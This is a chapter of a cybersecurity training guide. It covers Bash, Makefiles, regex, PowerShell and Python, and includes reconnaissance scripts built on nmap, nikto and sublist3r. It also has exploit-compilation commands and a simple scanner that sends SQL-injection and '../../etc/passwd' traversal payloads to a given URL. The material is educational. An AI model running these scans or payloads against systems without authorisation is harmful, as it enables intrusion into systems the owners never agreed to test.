# 🤖 SECTION 9: AUTOMATION, SCRIPTING, PROGRAMMING & SECURITY TOOLS

---

## PART 1: WHY AUTOMATION MATTERS IN CYBERSECURITY

### The Power of Automation

**Definition:**
Using scripts and tools to perform repetitive or large-scale tasks automatically, without manual intervention.

**Impact:**
- Turns **manual work → scalable operations**
- Scales **one target → thousands of targets**
- Converts **human time → script time**

### Real-World Examples

| Scenario | Manual Approach | Automated Approach |
|----------|-----------------|-------------------|
| **Port Scanning 100 hosts** | Run nmap on each host individually (hours) | Loop through IP range with script (minutes) |
| **Parsing 1 million log entries** | Open in text editor, search manually (impossible) | Use grep/awk script to extract data (seconds) |
| **Brute-forcing 10,000 accounts** | Manually try passwords (impossible) | Hashcat with wordlist (minutes) |
| **Running daily security scans** | Manually run each scan daily (tedious) | Cron job runs automatically (zero effort) |
| **Extracting data from websites** | Copy-paste manually (hours per site) | Web scraping script (minutes for 1000 sites) |

### Why This Matters

- **Efficiency**: Complete hours of work in minutes
- **Scale**: Handle thousands of items instead of dozens
- **Consistency**: Same process every time (no human error)
- **Repeatability**: Run same scan daily/weekly without effort
- **Security**: Automate defensive tasks (patching, updates)

---

## PART 2: BASH (BOURNE AGAIN SHELL)

### What Is Bash?

**Bash (Bourne Again Shell)** is the default Linux shell and command interpreter. It's used for:
- Running individual commands
- Writing scripts for automation
- System administration
- Security testing

### Bash Fundamentals

#### Understanding Standard Streams

| Stream | Name | Default Destination | Example |
|--------|------|---------------------|---------|
| **STDIN** | Standard Input | Keyboard | Data flowing INTO a program |
| **STDOUT** | Standard Output | Terminal screen | Program output results |
| **STDERR** | Standard Error | Terminal screen | Program error messages |

**Key Concept:** These streams can be redirected to files, other programs, or null (discarded).

---

### Redirection Operators

#### Output Redirection

| Operator | Meaning | Example | Result |
|----------|---------|---------|--------|
| `>` | Overwrite file with output | `echo "hello" > file.txt` | Creates/overwrites file.txt with "hello" |
| `>>` | Append output to file | `echo "world" >> file.txt` | Adds "world" to end of file.txt |
| `2>` | Redirect STDERR only | `command 2> errors.txt` | Error messages go to errors.txt |
| `2>>` | Append STDERR to file | `command 2>> errors.txt` | Errors appended to errors.txt |
| `&>` | Redirect both STDOUT and STDERR | `command &> all.txt` | Everything goes to all.txt |
| `2>/dev/null` | Discard STDERR | `command 2>/dev/null` | Error messages are discarded |
| `&>/dev/null` | Discard everything | `command &>/dev/null` | All output is discarded (silent) |

#### Input Redirection

| Operator | Meaning | Example |
|----------|---------|---------|
| `<` | Use file as input | `sort < names.txt` |
| `<<` | Here-document (multiline input) | `cat << EOF` (reads until EOF) |

#### Piping Data Between Commands

| Operator | Meaning | Example |
|----------|---------|---------|
| `\|` | Pipe (send output to next command) | `cat file.txt \| grep "admin"` |
| `\|&` | Pipe STDOUT and STDERR | `command1 \|& command2` |

**Piping Example:**
```bash
# Without pipe (using file as intermediate)
cat large_file.txt > temp.txt
grep "ERROR" temp.txt > temp2.txt
sort temp2.txt > results.txt
rm temp.txt temp2.txt

# With pipes (efficient, no temp files)
cat large_file.txt | grep "ERROR" | sort > results.txt

# Even simpler
grep "ERROR" large_file.txt | sort > results.txt
```

---

### Shell Variables

#### Variable Types

| Type | Scope | Example | Usage |
|------|-------|---------|-------|
| **Local Variable** | Current shell only | `LOCAL_VAR=123` | `echo $LOCAL_VAR` |
| **Environment Variable** | Child processes | `export GLOBAL_VAR=value` | Passed to scripts/programs |
| **Read-only Variable** | Constant | `readonly CONST=456` | Cannot be changed |

#### Common Environment Variables

| Variable | Meaning | Example Value |
|----------|---------|----------------|
| `$HOME` | User's home directory | `/home/alice` |
| `$USER` | Current username | `alice` |
| `$PWD` | Current working directory | `/home/alice/documents` |
| `$OLDPWD` | Previous directory | `/home/alice` |
| `$PATH` | Command search path | `/usr/local/bin:/usr/bin:/bin` |
| `$SHELL` | Current shell | `/bin/bash` |
| `$SHLVL` | Shell nesting level | `1` or higher if nested |
| `$?` | Last command exit code | `0` (success) or non-zero (failure) |
| `$$` | Current process ID (PID) | `12345` |
| `$!` | Last background process PID | `12340` |
| `$0` | Script/shell name | `bash` or `/path/to/script.sh` |
| `$#` | Number of arguments | `3` (if 3 args passed) |
| `$*` | All arguments as single string | `arg1 arg2 arg3` |
| `$@` | All arguments as array | `arg1 arg2 arg3` (preserves spacing) |

**Exit Code Meanings:**
```bash
$? = 0  → Success (command worked)
$? = 1  → General error
$? = 2  → Misuse of shell command
$? = 127 → Command not found
$? = 128 → Invalid argument to exit
$? = 130 → Terminated by Ctrl+C
```

#### Modifying PATH

**Problem:** You download a tool binary, but it's not in your PATH, so you can't run it from anywhere.

**Solution:** Add directory to PATH.

```bash
# View current PATH
echo $PATH
# Output: /usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin

# Add new directory to PATH
export PATH=$PATH:/home/alice/tools

# Verify
echo $PATH
# Now /home/alice/tools is at the end

# Now you can run tools from /home/alice/tools from anywhere
nmap  # Works if nmap in PATH
/home/alice/tools/custom-tool  # Works because in PATH
```

---

### Useful Linux Commands Reference

This comprehensive table covers essential commands organized by category.

#### File Operations

| Command | Meaning | Example |
|---------|---------|---------|
| `ls -lah` | List files (all, hidden, human-readable) | `ls -lah /etc` |
| `pwd` | Print working directory | `pwd` |
| `cd /path` | Change directory | `cd /home/user` |
| `cp -R source dest` | Copy directory recursively | `cp -R folder1 folder2` |
| `mv source dest` | Move/rename files | `mv old.txt new.txt` |
| `rm -rf directory` | Delete recursively (DANGEROUS) | `rm -rf old_folder` |
| `rmdir directory` | Remove empty directory | `rmdir empty_folder` |
| `touch file` | Create empty file or update timestamp | `touch test.txt` |
| `cat > file` | Write to file (Ctrl+D to exit) | `cat > notes.txt` |
| `cat >> file` | Append to file (Ctrl+D to exit) | `cat >> notes.txt` |
| `nl file` | Number lines in file | `nl file.txt` |
| `head -n 20 file` | Show first 20 lines | `head -n 20 log.txt` |
| `tail -n 20 file` | Show last 20 lines | `tail -n 20 log.txt` |
| `tail -n+200 file` | Show from line 200 onward | `tail -n+200 log.txt` |
| `more / less file` | View file with pagination | `less /var/log/auth.log` |

#### Text Search & Processing

| Command | Meaning | Example |
|---------|---------|---------|
| `grep "pattern" file` | Search for text pattern | `grep "ERROR" log.txt` |
| `grep -r "pattern" /path` | Recursive search in directory | `grep -r "TODO" /home/user` |
| `grep -i "pattern"` | Case-insensitive search | `grep -i "error" log.txt` |
| `grep -v "pattern"` | Invert (show non-matching lines) | `grep -v "^#" config.txt` (skip comments) |
| `grep -c "pattern"` | Count matches | `grep -c "ERROR" log.txt` |
| `sed 's/old/new/g' file` | Replace text (global) | `sed 's/foo/bar/g' file.txt` |
| `sed -i 's/old/new/g' file` | Replace in-place | `sed -i 's/old/new/g' file.txt` |
| `awk '{print $1, $3}' file` | Extract columns | `awk '{print $1, $3}' data.txt` |
| `sort file` | Sort lines | `sort names.txt` |
| `sort -u file` | Sort and remove duplicates | `sort -u users.txt` |
| `uniq file` | Remove consecutive duplicates | `uniq data.txt` |
| `wc -l file` | Count lines | `wc -l log.txt` |

#### File Finding

| Command | Meaning | Example |
|---------|---------|---------|
| `find / -type f -name "*.txt"` | Find files by name | `find /home -type f -name "*.log" 2>/dev/null` |
| `find / -type d -name "config"` | Find directories | `find / -type d -name "config"` |
| `find / -type f -size +100M` | Find by size | `find / -type f -size +1G` (> 1GB) |
| `find / -type f -mtime -7` | Find recently modified | `find / -mtime -7` (last 7 days) |
| `locate filename` | Fast database-based search | `locate report.docx` |
| `whereis command` | Find binary, source, man pages | `whereis ls` |
| `which command` | Show command path in PATH | `which python` |

#### Process & System Monitoring

| Command | Meaning | Example |
|---------|---------|---------|
| `ps aux` | List all running processes | `ps aux` |
| `ps aux \| grep "process"` | Find specific process | `ps aux | grep "nginx"` |
| `top` | Live process monitoring | `top` |
| `htop` | Enhanced process viewer | `htop` |
| `kill PID` | Terminate process | `kill 12345` |
| `kill -9 PID` | Force kill process | `kill -9 12345` (SIGKILL) |
| `df -h` | Disk usage (human-readable) | `df -h` |
| `du -sh directory` | Directory size | `du -sh /home/user` |
| `free -h` | Memory usage | `free -h` |
| `uname -a` | System info (kernel, OS) | `uname -a` |
| `lscpu` | CPU information | `lscpu` |

#### Network Configuration

| Command | Meaning | Example |
|---------|---------|---------|
| `ifconfig eth0 192.168.1.100/24` | Set IP address | `ifconfig eth0 192.168.1.100/24` |
| `ifconfig eth0 up` | Enable interface | `ifconfig eth0 up` |
| `ifconfig eth0 down` | Disable interface | `ifconfig eth0 down` |
| `ifconfig eth0 hw ether 00:11:22:33:44:55` | Change MAC address | `ifconfig eth0 hw ether 00:11:22:33:44:55` |
| `route add default gw 192.168.1.1` | Add default gateway | `route add default gw 192.168.1.1` |
| `dhclient eth0` | Request DHCP IP | `dhclient eth0` |
| `iwconfig` | Wireless settings | `iwconfig` |

#### Network Commands

| Command | Meaning | Example |
|---------|---------|---------|
| `ip a` | Show IP addresses | `ip a` |
| `ifconfig` | Legacy network info | `ifconfig` |
| `netstat -ano` | Show network connections | `netstat -ano` |
| `ss -tuln` | Show listening ports | `ss -tuln` |
| `route` | Show routing table | `route` |
| `arp -a` | Show ARP table | `arp -a` |
| `ping hostname` | Test connectivity | `ping google.com` |
| `traceroute hostname` | Show path to host | `traceroute google.com` |
| `nslookup hostname` | DNS lookup | `nslookup google.com` |
| `dig hostname` | Advanced DNS lookup | `dig google.com` |
| `dig @8.8.8.8 google.com` | Query specific DNS server | `dig @8.8.8.8 google.com` |
| `host hostname` | DNS lookup | `host google.com` |

#### User Management

| Command | Meaning | Example |
|---------|---------|---------|
| `adduser username` | Interactive user creation | `adduser john` |
| `useradd username` | Low-level user add | `useradd jane` |
| `passwd username` | Change password | `passwd john` |
| `passwd -e username` | Force password change | `passwd -e john` |
| `passwd -l username` | Lock account | `passwd -l john` |
| `passwd -u username` | Unlock account | `passwd -u john` |
| `id` | Show current user info | `id` |
| `groups` | Show user's groups | `groups` |
| `whoami` | Show current username | `whoami` |
| `su username` | Switch user | `su john` |
| `sudo command` | Run as root | `sudo apt update` |
| `visudo` | Edit sudoers safely | `visudo` |
| `chown user:group file` | Change file owner | `chown john:staff file.txt` |
| `chmod 755 file` | Change file permissions | `chmod 755 script.sh` |

#### Permissions Explained

```bash
chmod 755 file
  │││
  ├─ Owner: 7 = read(4) + write(2) + execute(1) = 7
  ├─ Group: 5 = read(4) + execute(1) = 5
  └─ Other: 5 = read(4) + execute(1) = 5

Result:
- Owner can do anything (rwx)
- Group can read and execute (r-x)
- Others can read and execute (r-x)

Common permissions:
755: Executable (scripts, programs)
644: Readable text file
700: Owner only access (private)
```

#### Package Management (Debian/Ubuntu)

| Command | Meaning | Example |
|---------|---------|---------|
| `apt update` | Update package list | `apt update` |
| `apt upgrade` | Upgrade packages | `apt upgrade` |
| `apt dist-upgrade` | Distribution upgrade | `apt dist-upgrade` |
| `apt install package` | Install package | `apt install vim` |
| `apt remove package` | Remove package | `apt remove nano` |
| `apt purge package` | Remove with config files | `apt purge vim` |
| `apt-cache search term` | Search packages | `apt-cache search python` |
| `apt-get autoremove` | Remove unused packages | `apt-get autoremove` |
| `dpkg -i package.deb` | Install .deb file | `dpkg -i app.deb` |
| `dpkg -l` | List installed packages | `dpkg -l` |

#### Archive & Compression

| Command | Meaning | Example |
|---------|---------|---------|
| `tar -cf archive.tar files` | Create tar archive | `tar -cf backup.tar folder/` |
| `tar -xf archive.tar` | Extract tar | `tar -xf backup.tar` |
| `tar -czf archive.tar.gz files` | Create gzipped tar | `tar -czf backup.tar.gz folder/` |
| `tar -xzf archive.tar.gz` | Extract gzipped tar | `tar -xzf backup.tar.gz` |
| `gzip file` | Compress file | `gzip file.txt` |
| `gunzip file.gz` | Decompress file | `gunzip file.txt.gz` |
| `zip -r archive.zip dir` | Create zip archive | `zip -r archive.zip folder/` |
| `unzip archive.zip` | Extract zip | `unzip archive.zip` |

#### Shell Features & Tricks

| Command | Meaning | Example |
|---------|---------|---------|
| `history` | Show command history | `history` |
| `!!` | Repeat previous command | `!!` (runs last command) |
| `!30` | Run command #30 from history | `!30` |
| `sudo !!` | Run previous command as sudo | `sudo !!` |
| `alias ll='ls -la'` | Create shortcut | `alias ll='ls -la'` |
| `unalias ll` | Remove alias | `unalias ll` |
| `export VAR=value` | Set environment variable | `export PATH=$PATH:/new` |
| `source ~/.bashrc` | Reload shell config | `source ~/.bashrc` |
| `eval "command"` | Execute string as command | `eval "ls -lah"` |
| `exec command` | Replace shell with command | `exec bash` |
| `type command` | Show command type | `type ls` (built-in, function, file) |
| `which command` | Show command path | `which python` |
| `cd -` | Go to previous directory | `cd -` |

---

### Bash Scripting Basics

#### Simple Bash Script Example

```bash
#!/bin/bash
# Script to ping multiple hosts

# Read IPs from file
for ip in $(cat ips.txt); do
  echo "Pinging $ip..."
  ping -c 1 $ip
  
  if [ $? -eq 0 ]; then
    echo "$ip is UP"
  else
    echo "$ip is DOWN"
  fi
done
```

**How to use:**
```bash
# Make script executable
chmod +x script.sh

# Run script
./script.sh

# Or run with bash explicitly
bash script.sh
```

---

#### Bash Scripting for Security: Automated Recon

```bash
#!/bin/bash
# Automated security reconnaissance script

# Check if target provided
if [ $# -eq 0 ]; then
  echo "Usage: $0 <target_domain>"
  exit 1
fi

TARGET=$1
OUTPUT_DIR="recon_${TARGET}_$(date +%Y%m%d_%H%M%S)"
mkdir -p $OUTPUT_DIR

echo "[*] Starting security reconnaissance on $TARGET"
echo "[*] Results will be saved to $OUTPUT_DIR"

# DNS Enumeration
echo "[*] Step 1: DNS Enumeration"
dnsrecon -d $TARGET -t std -j $OUTPUT_DIR/dns.json 2>/dev/null
if [ $? -eq 0 ]; then
  echo "[+] DNS enumeration completed"
else
  echo "[-] DNS enumeration failed (dnsrecon not installed?)"
fi

# Subdomain Enumeration
echo "[*] Step 2: Subdomain Enumeration"
sublist3r -d $TARGET -o $OUTPUT_DIR/subdomains.txt 2>/dev/null
if [ $? -eq 0 ]; then
  echo "[+] Subdomain enumeration completed"
else
  echo "[-] Subdomain enumeration failed (sublist3r not installed?)"
fi

# Port Scanning
echo "[*] Step 3: Port Scanning"
nmap -sS -sV -O -p- $TARGET -oA $OUTPUT_DIR/nmap 2>/dev/null
if [ $? -eq 0 ]; then
  echo "[+] Port scanning completed"
else
  echo "[-] Port scanning failed"
fi

# Web Application Scanning
echo "[*] Step 4: Web Application Scanning"
nikto -h https://$TARGET -o $OUTPUT_DIR/nikto.txt 2>/dev/null
if [ $? -eq 0 ]; then
  echo "[+] Web scanning completed"
else
  echo "[-] Web scanning failed (nikto not installed?)"
fi

echo "[+] Reconnaissance complete!"
echo "[+] Results saved to: $OUTPUT_DIR"
echo "[+] Files:"
ls -lh $OUTPUT_DIR
```

**Key Features:**
- Takes target as argument: `./recon.sh example.com`
- Creates timestamped output directory
- Runs multiple security tools in sequence
- Error checking (if tool fails, continues)
- Saves results to organized directory
- Final summary of results

---

#### Bash Conditional Logic

```bash
#!/bin/bash
# Examples of conditional logic

# Simple if-else
if [ $? -eq 0 ]; then
  echo "Success"
else
  echo "Failed"
fi

# Multiple conditions
if [ -f "/etc/passwd" ] && [ -x /bin/bash ]; then
  echo "File exists and bash is executable"
fi

# File tests
if [ -f "$file" ]; then echo "File exists"; fi          # -f: file
if [ -d "$dir" ]; then echo "Directory exists"; fi      # -d: directory
if [ -x "$file" ]; then echo "File is executable"; fi   # -x: executable
if [ -r "$file" ]; then echo "File is readable"; fi     # -r: readable
if [ -w "$file" ]; then echo "File is writable"; fi     # -w: writable

# String comparisons
if [ "$str1" = "$str2" ]; then echo "Strings equal"; fi
if [ "$str1" != "$str2" ]; then echo "Strings different"; fi
if [ -z "$str" ]; then echo "String is empty"; fi       # -z: zero length
if [ -n "$str" ]; then echo "String is not empty"; fi   # -n: non-zero length

# Numeric comparisons
if [ $num1 -eq $num2 ]; then echo "Equal"; fi           # -eq: equal
if [ $num1 -ne $num2 ]; then echo "Not equal"; fi       # -ne: not equal
if [ $num1 -lt $num2 ]; then echo "Less than"; fi       # -lt: less than
if [ $num1 -le $num2 ]; then echo "Less or equal"; fi   # -le: less than or equal
if [ $num1 -gt $num2 ]; then echo "Greater than"; fi    # -gt: greater than
if [ $num1 -ge $num2 ]; then echo "Greater or equal"; fi # -ge: greater than or equal
```

---

#### Bash Loops

```bash
#!/bin/bash
# Loop examples

# For loop - iterate over list
for i in 1 2 3 4 5; do
  echo "Number: $i"
done

# For loop - iterate over files
for file in *.txt; do
  echo "Processing $file"
done

# For loop - C-style
for ((i=1; i<=5; i++)); do
  echo "Count: $i"
done

# While loop
count=1
while [ $count -le 5 ]; do
  echo "Count: $count"
  ((count++))
done

# Until loop (opposite of while)
count=1
until [ $count -gt 5 ]; do
  echo "Count: $count"
  ((count++))
done

# Reading file line by line
while IFS= read -r line; do
  echo "Line: $line"
done < /path/to/file.txt
```

---

### Important Networking Configuration Files

```bash
# Debian/Ubuntu network configuration
/etc/network/interfaces

# DNS servers (often auto-managed by NetworkManager)
/etc/resolv.conf

# Static hostname-to-IP mappings (checked before DNS)
/etc/hosts
Example:
127.0.0.1       localhost
192.168.1.100   myserver.local

# System hostname
/etc/hostname

# Name resolution order (which service to use first)
/etc/nsswitch.conf
Example:
hosts: files mdns4_minimal [NOTFOUND=return] dns mdns4
```

---

#### Shell Initialization Files

When bash starts, it loads configuration from multiple files in order:

| File | When Loaded | Purpose |
|------|------------|---------|
| `/etc/profile` | Login shells | System-wide settings |
| `~/.profile` | Login shells | User-specific settings |
| `~/.bashrc` | Interactive non-login shells | Shell aliases, functions |
| `/etc/bash.bashrc` | Non-login shells | System-wide interactive settings |

**Login vs Non-login Shell:**
- **Login Shell**: `ssh user@host` (reads /etc/profile and ~/.profile)
- **Non-login Shell**: `bash` within terminal (reads ~/.bashrc)

**Setup PATH in ~/.bashrc:**
```bash
# Add custom directory to PATH
export PATH="$HOME/.local/bin:$PATH"

# Create aliases
alias ll='ls -lah'
alias grep='grep --color=auto'

# Set environment variables
export EDITOR=vim
```

---

## PART 3: BASH SCRIPTING FOR SECURITY

### Security Reconnaissance Script (Expanded)

A complete example with error handling, logging, and parallel processing:

```bash
#!/bin/bash
# Comprehensive security recon framework

set -e  # Exit on any error
set -u  # Error on undefined variables

TARGET=${1:?Usage: $0 <target_domain>}
OUTPUT_DIR="recon_${TARGET}_$(date +%Y%m%d_%H%M%S)"
LOG_FILE="$OUTPUT_DIR/recon.log"

# Create output directory
mkdir -p "$OUTPUT_DIR"

# Logging function
log() {
  local level=$1
  shift
  local message="$*"
  local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
  echo "[$timestamp] [$level] $message" | tee -a "$LOG_FILE"
}

log "INFO" "Starting reconnaissance on $TARGET"
log "INFO" "Output directory: $OUTPUT_DIR"

# DNS Enumeration with error handling
log "INFO" "Starting DNS enumeration..."
if command -v dnsrecon &> /dev/null; then
  dnsrecon -d "$TARGET" -t std -j "$OUTPUT_DIR/dns.json" &>> "$LOG_FILE" && \
    log "SUCCESS" "DNS enumeration complete" || \
    log "ERROR" "DNS enumeration failed"
else
  log "WARNING" "dnsrecon not installed, skipping DNS enumeration"
fi

# Parallel port scanning on detected hosts
log "INFO" "Starting port scanning on $(cat $OUTPUT_DIR/dns.json | jq '.dns_a_records | length' 2>/dev/null || echo "unknown") hosts"
# For each IP found in DNS results, run nmap in background
while IFS= read -r ip; do
  nmap -sS -sV -O "$ip" -oA "$OUTPUT_DIR/nmap_$ip" &>> "$LOG_FILE" &
done < <(grep -oE '\b([0-9]{1,3}\.){3}[0-9]{1,3}\b' "$OUTPUT_DIR/dns.json" 2>/dev/null | sort -u)

# Wait for all background jobs
wait
log "SUCCESS" "Port scanning complete"

log "INFO" "Reconnaissance complete. Results in $OUTPUT_DIR"
```

---

### Bash Scripts for Security Tasks

#### 1. Port Scan Automation

```bash
#!/bin/bash
# Scan multiple hosts and save results

HOSTS="192.168.1.1 192.168.1.2 192.168.1.3"
OPEN_PORTS_FILE="open_ports.txt"

> $OPEN_PORTS_FILE  # Clear file

for host in $HOSTS; do
  echo "Scanning $host..."
  
  for port in 22 80 443 3306 5432 8080; do
    timeout 1 bash -c "echo >/dev/tcp/$host/$port" 2>/dev/null && \
      echo "$host:$port OPEN" >> $OPEN_PORTS_FILE
  done
done

echo "Open ports found:"
cat $OPEN_PORTS_FILE
```

#### 2. Log Analysis Script

```bash
#!/bin/bash
# Analyze auth logs for failed login attempts

LOG_FILE="/var/log/auth.log"
THRESHOLD=5  # Alert if more than 5 failures

echo "Analyzing failed logins..."

# Extract failed login attempts
grep "Failed password" $LOG_FILE | \
  awk '{print $(NF-2)}' | \
  sort | uniq -c | sort -rn | \
  while read count ip; do
    if [ $count -gt $THRESHOLD ]; then
      echo "ALERT: $ip has $count failed login attempts!"
    fi
  done
```

#### 3. Backup Script with Encryption

```bash
#!/bin/bash
# Automated encrypted backup

SOURCE_DIR="/home/user/important"
BACKUP_NAME="backup_$(date +%Y%m%d).tar.gz.gpg"
BACKUP_DIR="/mnt/backup"

echo "Starting backup of $SOURCE_DIR..."

# Create tar.gz and encrypt with GPG
tar -czf - "$SOURCE_DIR" | \
  gpg --symmetric --cipher-algo AES256 \
  --output "$BACKUP_DIR/$BACKUP_NAME"

# Verify backup created
if [ -f "$BACKUP_DIR/$BACKUP_NAME" ]; then
  echo "Backup created: $BACKUP_NAME"
  echo "Size: $(du -h $BACKUP_DIR/$BACKUP_NAME | cut -f1)"
else
  echo "ERROR: Backup failed"
  exit 1
fi
```

---

## PART 4: MAKEFILES & BUILD AUTOMATION

### What Is a Makefile?

**Makefile** is a build automation file that:
- Defines dependencies between files
- Specifies commands to build targets
- Avoids rebuilding unchanged files
- Simplifies complex build processes

#### Basic Makefile Structure

```makefile
# Simple format
target: dependencies
	command_to_build_target

# Example
program: main.c utils.c
	gcc -o program main.c utils.c -Wall

# Running make
$ make              # Builds first target (program)
$ make clean        # Runs clean target
```

#### Complete Makefile Example

```makefile
# Compiler and flags
CC = gcc
CFLAGS = -Wall -Wextra -g -O2
LDFLAGS = -lm

# Files
SOURCES = main.c utils.c parser.c
OBJECTS = $(SOURCES:.c=.o)
EXECUTABLE = myprogram

# Targets
all: $(EXECUTABLE)

$(EXECUTABLE): $(OBJECTS)
	$(CC) $(LDFLAGS) -o $@ $^
	@echo "Build complete: $@"

%.o: %.c
	$(CC) $(CFLAGS) -c $< -o $@

clean:
	rm -f $(OBJECTS) $(EXECUTABLE)
	@echo "Cleaned build files"

install: $(EXECUTABLE)
	cp $(EXECUTABLE) /usr/local/bin/
	@echo "Installed to /usr/local/bin/"

.PHONY: all clean install
```

**Key Concepts:**
- `$@` = Target name
- `$<` = First dependency
- `$^` = All dependencies
- `.PHONY` = Targets that aren't files

---

## PART 5: COMPILATION & MANUAL EXPLOITATION

### Compiling C Exploit Code

```bash
# Basic compilation
gcc -o exploit 44298.c

# With security flags
gcc -Wall -g -O2 exploit.c -o exploit

# With static linking (portable)
gcc -static exploit.c -o exploit

# Cross-compile for Windows (from Linux)
i686-w64-mingw32-gcc exploit.c -o exploit.exe

# Cross-compile for ARM (Raspberry Pi, etc.)
arm-linux-gnueabihf-gcc exploit.c -o exploit_arm

# Execute
./exploit
./exploit target_ip 445
```

### Python Exploitation Framework

```python
#!/usr/bin/env python3
# Example Python exploit framework

import socket
import sys
import subprocess

def check_target(host, port):
    """Check if target is accessible"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        result = s.connect_ex((host, int(port)))
        s.close()
        return result == 0
    except:
        return False

def exploit(host, port):
    """Run exploit against target"""
    print(f"[*] Targeting {host}:{port}")
    
    if not check_target(host, port):
        print("[-] Target unreachable")
        return False
    
    print("[+] Target is accessible")
    
    # Exploit logic here
    # ...
    
    return True

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)
    
    host = sys.argv[1]
    port = sys.argv[2]
    
    exploit(host, port)
```

---

## PART 6: REGULAR EXPRESSIONS (REGEX)

### What Is Regex?

**Regular Expressions** are patterns used to match and extract text from strings and files.

#### Basic Regex Patterns

| Pattern | Meaning | Example |
|---------|---------|---------|
| `.` | Any single character | `a.c` matches "abc", "adc" |
| `*` | 0 or more of previous | `a*b` matches "b", "ab", "aab" |
| `+` | 1 or more of previous | `a+b` matches "ab", "aab" (not "b") |
| `?` | 0 or 1 of previous | `colou?r` matches "color", "colour" |
| `^` | Start of line | `^admin` matches "admin" at start |
| `$` | End of line | `admin$` matches "admin" at end |
| `[abc]` | Character class (a, b, or c) | `[0-9]` matches any digit |
| `[^abc]` | Negated class (NOT a, b, or c) | `[^0-9]` matches any non-digit |
| `\d` | Digit (0-9) | `\d{3}-\d{3}-\d{4}` matches phone numbers |
| `\w` | Word character (a-z, A-Z, 0-9, _) | `\w+` matches "username" |
| `\s` | Whitespace | `\s+` matches spaces, tabs, newlines |
| `(...)` | Group | `(cat\|dog)` matches "cat" or "dog" |
| `\|` | OR | `cat\|dog` matches "cat" or "dog" |

#### Regex Examples

```bash
# Find emails in log file
grep -E '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' file.txt

# Find IP addresses
grep -E '\b([0-9]{1,3}\.){3}[0-9]{1,3}\b' file.txt

# Find lines with numbers only
grep -E '^[0-9]+$' file.txt

# Find lines starting with # (comments)
grep -E '^#' config.txt

# Extract usernames from log
grep "Failed password for" auth.log | grep -oE "for \K[^ ]+" 

# Find URLs
grep -oE 'http[s]?://[^[:space:]]*' file.txt

# Find Windows file paths
grep -E 'C:\\\\[^\s]+' file.txt
```

---

## PART 7: POWERSHELL (WINDOWS AUTOMATION)

### What Is PowerShell?

**PowerShell** is Microsoft's command-line shell and scripting language for Windows administration and offensive security tasks.

#### Common PowerShell Commands

| Command | Meaning | Example |
|---------|---------|---------|
| `Get-Process` | List running processes | `Get-Process` |
| `Get-Process \| Where-Object {$_.Name -eq "explorer"}` | Find specific process | Filter processes |
| `Stop-Process -Name "process_name"` | Kill process | `Stop-Process -Name "explorer"` |
| `Get-Service` | List services | `Get-Service` |
| `Get-Service \| Where-Object {$_.Status -eq "Running"}` | List running services | Filter services |
| `Start-Service "service_name"` | Start service | `Start-Service "Windows Update"` |
| `Stop-Service "service_name"` | Stop service | `Stop-Service "Windows Update"` |
| `Get-LocalUser` | List local users | `Get-LocalUser` |
| `Get-LocalUser \| Select-Object Name, Enabled` | List usernames and status | Filter output |
| `Invoke-WebRequest -Uri "http://..."` | Download file | `Invoke-WebRequest -Uri "http://example.com/file.exe" -OutFile "C:\Temp\file.exe"` |
| `Test-NetConnection -ComputerName "host" -Port 80` | Test network connectivity | Ping + port test |
| `Get-NetIPConfiguration` | Show network config | `Get-NetIPConfiguration` |
| `Invoke-Command -ComputerName "remote" -ScriptBlock {...}` | Run command on remote computer | Remote execution |

#### PowerShell ISE

**ISE (Integrated Scripting Environment)** is PowerShell's GUI for writing and debugging scripts:
- Syntax highlighting
- Integrated debugger
- Help integration
- Script running

```powershell
# Launch ISE
powershell_ise
```

---

## PART 8: PYTHON IN CYBERSECURITY

### Why Python?

Python is ideal for security work because:
- **Easy to learn**: Clean syntax
- **Powerful libraries**: requests, paramiko, pwntools
- **Cross-platform**: Windows, Linux, Mac
- **Rapid development**: Write exploits quickly
- **Popular in infosec**: Lots of tools and frameworks

### Basic Python Socket Scan

```python
import socket

def scan_port(host, port):
    """Check if port is open"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        result = s.connect_ex((host, port))
        s.close()
        
        if result == 0:
            print(f"[+] Port {port} is OPEN")
        else:
            print(f"[-] Port {port} is CLOSED")
    except socket.gaierror:
        print("[-] Hostname could not be resolved")
    except socket.error:
        print("[-] Could not connect to server")

# Scan common ports
host = "example.com"
common_ports = [22, 80, 443, 3306, 5432, 8080]

print(f"Scanning {host}...")
for port in common_ports:
    scan_port(host, port)
```

### Python Exploit Example

```python
#!/usr/bin/env python3
# Simple vulnerability scanner

import requests
import sys

def check_vulnerable(url):
    """Check for common vulnerabilities"""
    
    # Check for SQL injection
    sql_payload = "' OR '1'='1"
    try:
        response = requests.get(f"{url}?id={sql_payload}", timeout=5)
        if "SQL" in response.text or "error" in response.text:
            print("[!] Possible SQL injection found")
    except:
        pass
    
    # Check for directory traversal
    traversal = "../../etc/passwd"
    try:
        response = requests.get(f"{url}/{traversal}", timeout=5)
        if "root:" in response.text:
            print("[!] Possible directory traversal found")
    except:
        pass
    
    # Check for outdated software
    try:
        response = requests.get(url, timeout=5)
        server = response.headers.get("Server", "Unknown")
        print(f"[*] Server: {server}")
    except:
        print("[-] Could not connect")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <url>")
        sys.exit(1)
    
    url = sys.argv[1]
    check_vulnerable(url)
```

---

## PART 9: PROGRAMMING LANGUAGES FOR SECURITY

### Language Overview

| Language | Best For | Used In |
|----------|----------|---------|
| **C** | Low-level exploits, system tools | Metasploit modules, kernel exploits |
| **C++** | Complex tools, performance-critical code | Advanced malware, sophisticated exploits |
| **Python** | Rapid development, scripting | Security tools, automation, quick exploits |
| **Ruby** | Metasploit, rapid framework development | Metasploit framework |
| **C#** | Windows-specific tools, reverse engineering | Windows exploitation, .NET tools |
| **JavaScript** | Web exploitation, browser-based attacks | Web security, XSS, CSRF |
| **Go** | Fast, concurrent network tools | Modern security tools, penetration testing |
| **Rust** | Memory-safe systems programming | Secure replacement for C tools |

---

## PART 10: WORDLISTS & PASSWORD CRACKING

### Wordlist Tools

| Tool | Purpose | Usage |
|------|---------|-------|
| **Crunch** | Generate custom wordlists | `crunch 8 8 abc123 -o wordlist.txt` |
